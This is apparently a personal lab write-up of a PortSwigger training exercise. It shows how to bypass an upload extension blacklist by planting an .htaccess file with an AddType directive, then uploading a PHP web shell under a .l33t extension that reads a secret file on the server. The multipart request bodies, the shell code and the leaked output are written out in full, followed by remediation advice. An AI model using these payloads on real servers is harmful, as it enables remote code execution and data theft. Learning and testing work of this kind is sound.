---
title: "PortSwigger Lab — Web Shell Upload via Extension Blacklist Bypass"
date: 2026-12-15
tags:
  - writeup
  - portswigger
  - file-upload
  - remote-code-execution
  - web-shell
  - apache-htaccess
draft: false
---

> [!summary] Executive Summary
> This lab blocks uploads by file extension — a direct `.php` upload is rejected outright. Rather than attacking the blacklist's matching logic, this lab exploits a **fundamental flaw in the blacklist's scope**: the Apache server reads a `.htaccess` file from inside the upload directory itself, and `.htaccess` is not on the blocked-extensions list. By uploading a malicious `.htaccess` file containing an `AddType` directive, an arbitrary extension (`.l33t`) can be mapped to the PHP execution handler. From that point on, any file uploaded with a `.l33t` extension is executed as PHP by Apache — completely bypassing the `.php` extension check, since the uploaded web shell itself never needs a blacklisted extension at all.

## Reconnaissance & Enumeration

The lab description notes that "certain file extensions are blacklisted," but that the defense is bypassable due to a flaw in the blacklist's configuration:

![[fileupload4-1-lab-overview.png]]

Attempting to upload a PHP web shell (`exploit.php`) containing:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

...is rejected outright:

![[fileupload4-2-php-extension-blocked.png]]

```
Sorry, php files are not allowed
Sorry, there was an error uploading your file.
```

The `POST /my-account/avatar` upload response headers reveal the server is running Apache — a detail that becomes significant, since Apache honors per-directory `.htaccess` configuration files placed anywhere underneath the web root, including inside an upload directory populated entirely by attacker-controlled files.

## Exploitation

The avatar upload request was sent to Burp Repeater. Rather than attempting to disguise a PHP file, the upload was instead used to plant a malicious `.htaccess` configuration file into the `avatars/` directory. The multipart part's `filename` was set to `.htaccess`, its `Content-Type` changed to `text/plain` (an allowed type, since `.htaccess` has no inherent MIME type of its own), and its contents replaced with an Apache directive:

```
Content-Disposition: form-data; name="avatar"; filename=".htaccess"
Content-Type: text/plain

AddType application/x-httpd-php .l33t
```

This directive tells Apache's `mod_php` module to treat any file with the arbitrary `.l33t` extension as executable PHP — an extension that is not on the upload blacklist, since the developers never anticipated it being mapped to PHP execution in the first place. The upload succeeds:

![[fileupload4-3-htaccess-uploaded.png]]

```
The file avatars/.htaccess has been uploaded.
```

Returning to the original web shell upload request, the only change needed was renaming the file from `exploit.php` to `exploit.l33t` — the PHP payload itself was left completely untouched:

![[fileupload4-4-exploit-l33t-uploaded.png]]

```
Content-Disposition: form-data; name="avatar"; filename="exploit.l33t"
Content-Type: text/plain

<?php echo file_get_contents('/home/carlos/secret'); ?>
```

```
The file avatars/exploit.l33t has been uploaded.
```

Since the extension `.l33t` is not PHP and is not on the blacklist, this upload is accepted without triggering any filter. Requesting the file then shows Apache executing it as PHP, exactly as the malicious `.htaccess` instructed:

![[fileupload4-5-get-exploit-l33t-secret-leaked.png]]

```http
GET /files/avatars/exploit.l33t HTTP/2

HTTP/2 200 OK
...
5GMhaotEKdlEpAMVUqgr9kVeQhMn71Uz
```

The secret is submitted through the lab's "Submit solution" dialog:

![[fileupload4-6-submit-solution-dialog.png]]

Confirming the lab as solved:

![[fileupload4-7-lab-solved.png]]

## Privilege Escalation

Not applicable — as with the earlier labs in this series, achieving arbitrary PHP execution on the server is itself the full compromise; reading `carlos`'s secret is simply the lab's proof-of-impact mechanism.

## Remediation

- **Never allow uploaded directories to be writable with server-interpretable configuration files.** Apache's `AllowOverride` directive should be set to `None` for any directory that accepts user uploads, so that a planted `.htaccess` file has no effect regardless of its content.
- **Use an allowlist of permitted extensions, not a blacklist.** A blacklist must anticipate every dangerous extension and every file the web server might treat as executable (`.htaccess`, `.php5`, `.phtml`, web.config on IIS, etc.) — an allowlist of genuinely safe extensions (`.jpg`, `.png`, `.gif`) is far smaller and much harder to bypass.
- **Store uploaded files outside the web root, or in a location where script execution is explicitly disabled at the web-server level** (not via a file the upload directory itself can influence) — this remains the most robust fix across every lab in this series, since it removes the entire class of "upload something executable" vulnerabilities regardless of extension or content-type tricks.
- **Validate file content, not just filename or extension**, as a secondary layer of defense.

## Lessons Learned

- This lab shows that an extension blacklist is not just a list of *dangerous file types* — it must also account for files that can *reconfigure the server's own interpretation of other files*. `.htaccess` itself is never executed as a script, so it is easy to overlook when building a blacklist focused on scripting extensions, yet it is far more dangerous because it can retroactively make an entire category of otherwise-safe extensions executable.
- This is a different root cause from [[2 - File Upload - Web Shell Upload via Content-Type Restriction Bypass|Lab 2]] (trusting client-supplied metadata) and from [[3 - File Upload - Web Shell Upload via Path Traversal|Lab 3]] (a decode-order mismatch in filename validation) — here the filter itself works exactly as designed, but its scope was simply incomplete. Three labs, three distinct categories of filter failure: trusting the wrong signal, mishandling the input format, and failing to enumerate the full attack surface the filter needs to cover.
- Practically, whenever a web application is confirmed to run Apache (or another server with similar per-directory configuration support) and accepts file uploads into a web-accessible directory, testing whether `.htaccess` itself can be uploaded should be a standard step — it is often a complete bypass for any extension-based restriction, regardless of how well the blacklist is otherwise written.
